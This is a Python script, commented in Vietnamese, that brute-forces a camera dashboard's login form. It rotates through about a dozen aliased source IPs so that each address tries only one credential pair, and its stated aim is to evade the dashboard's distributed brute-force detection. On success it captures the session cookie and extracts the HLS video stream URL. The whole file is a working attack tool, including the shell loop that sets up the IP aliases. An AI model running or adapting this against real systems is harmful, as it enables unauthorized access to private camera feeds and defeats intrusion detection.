"""
Brute-force PHAN TAN vao DASHBOARD (form-login + session, KHONG con la RTSP
Basic Auth) qua nhieu IP that (IP alias) tren cung may Kali. Moi IP nguon chi
thuc hien dung 1 lan thu user/pass, nham ne co che phat hien kieu "N IP khac
nhau trong T giay" cua dashboard (distributed brute-force detection).
CHUAN BI TRUOC (chay 1 lan, can du IP trong trong dai mang):
    for i in $(seq 150 160); do
        sudo ip addr add 192.168.1.$i/24 dev eth0 label eth0:$i
    done

Yeu cau: chay voi sudo (de bind socket vao IP alias).
"""

import socket
import re
import time
from urllib.parse import quote

TARGET_IP = "192.168.1.137"
TARGET_PORT = 7000           # dashboard (Flask), KHONG phai 8554 (RTSP) nua
LOGIN_PATH = "/login"
CAMERA_PATHS = ("/camera", "/")

# Danh sach IP nguon (alias) se dung luan phien - phai khop voi cac IP da gan
# o Buoc chuan bi.
SOURCE_IPS = [f"192.168.1.{i}" for i in range(150, 161)]


def _raw_http_request(src_ip, ip, port, method, path, body=None, cookie=None, timeout=7):
    """Gui 1 request HTTP THO qua socket bind vao src_ip (IP alias) - vi
    thu vien requests khong ho tro bind source IP de gia lap nhieu nguon
    tren cung may. Tra ve (status_code, headers_dict, body_text)."""
    header_lines = [f"{method} {path} HTTP/1.1", f"Host: {ip}:{port}", "Connection: close"]
    data = b""
    if body is not None:
        data = body.encode()
        header_lines.append("Content-Type: application/x-www-form-urlencoded")
        header_lines.append(f"Content-Length: {len(data)}")
    if cookie:
        header_lines.append(f"Cookie: {cookie}")
    request = ("\r\n".join(header_lines) + "\r\n\r\n").encode() + data

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(timeout)
    try:
        s.bind((src_ip, 0))        # ep socket dung dung IP alias nay lam nguon
        s.connect((ip, port))
        s.send(request)
        chunks = []
        while True:
            chunk = s.recv(4096)
            if not chunk:
                break
            chunks.append(chunk)
    finally:
        s.close()

    raw = b"".join(chunks).decode(errors="ignore")
    head, _, resp_body = raw.partition("\r\n\r\n")
    lines = head.split("\r\n")
    status_match = re.match(r"HTTP/\d\.\d (\d{3})", lines[0]) if lines else None
    status = int(status_match.group(1)) if status_match else 0
    headers = {}
    for line in lines[1:]:
        if ":" in line:
            k, _, v = line.partition(":")
            headers[k.strip().lower()] = v.strip()
    return status, headers, resp_body


def try_login_from_ip(src_ip, ip, port, user, pw, timeout=7):
    """POST /login tu 1 IP alias nguon. Thanh cong <=> server tra ve REDIRECT
    (3xx) toi /camera hoac / - sai thi server tra ve 200 kem lai trang login
    + thong bao loi, nen KHONG dung status==200 de ket luan dung/sai."""
    body = f"username={quote(user)}&password={quote(pw)}&next=%2F"
    try:
        status, headers, _ = _raw_http_request(
            src_ip, ip, port, "POST", LOGIN_PATH, body=body, timeout=timeout
        )
    except Exception as e:
        print(f"    loi voi source {src_ip}: {e}")
        return False, None
    if status in (301, 302, 303, 307, 308):
        cookie = headers.get("set-cookie", "").split(";")[0]
        return True, cookie
    return False, None


def extract_hls_url(src_ip, ip, port, cookie, timeout=5):
    """Dung cookie session vua dang nhap dung de doc /camera (hoac /) va lay
    URL HLS. Dashboard nay ghep URL bang JS tu location.hostname nen URL
    day du khong nam gon trong 1 chuoi - phai bat rieng phan ':port/path.m3u8'
    roi tu ghep lai voi IP target."""
    for path in CAMERA_PATHS:
        try:
            _, _, body = _raw_http_request(
                src_ip, ip, port, "GET", path, cookie=cookie, timeout=timeout
            )
        except Exception:
            continue
        match = re.search(r'["\'](https?://[^"\']+?\.m3u8)["\']', body)
        if match:
            return match.group(1)
        match2 = re.search(r'["\']:(\d{2,5})(/[^"\']+?\.m3u8)["\']', body)
        if match2:
            port_found, rel_path = match2.groups()
            return f"http://{ip}:{port_found}{rel_path}"
    return None


users = list(dict.fromkeys(open("users.txt").read().split()))
pws = list(dict.fromkeys(open("passwords.txt").read().split()))

combos = [(u, p) for u in users for p in pws]

start = time.time()
found = False
for i, (u, p) in enumerate(combos):
    src_ip = SOURCE_IPS[i % len(SOURCE_IPS)]   # luan phien qua tung IP alias
    print(f"[{src_ip}] Trying {u}:{p}")
    ok, cookie = try_login_from_ip(src_ip, TARGET_IP, TARGET_PORT, u, p)
    if ok:
        elapsed = time.time() - start
        print(f"\n[+] FOUND: {u}:{p} tu nguon {src_ip} - thoi gian: {elapsed:.1f}s\n")
        hls_url = extract_hls_url(src_ip, TARGET_IP, TARGET_PORT, cookie)
        if hls_url:
            print(f"[+] URL luong HLS: {hls_url}")
        else:
            print("[-] Dang nhap thanh cong nhung khong tim thay URL luong trong trang.")
        found = True
        break

if not found:
    print("Khong tim thay credential trong wordlist")
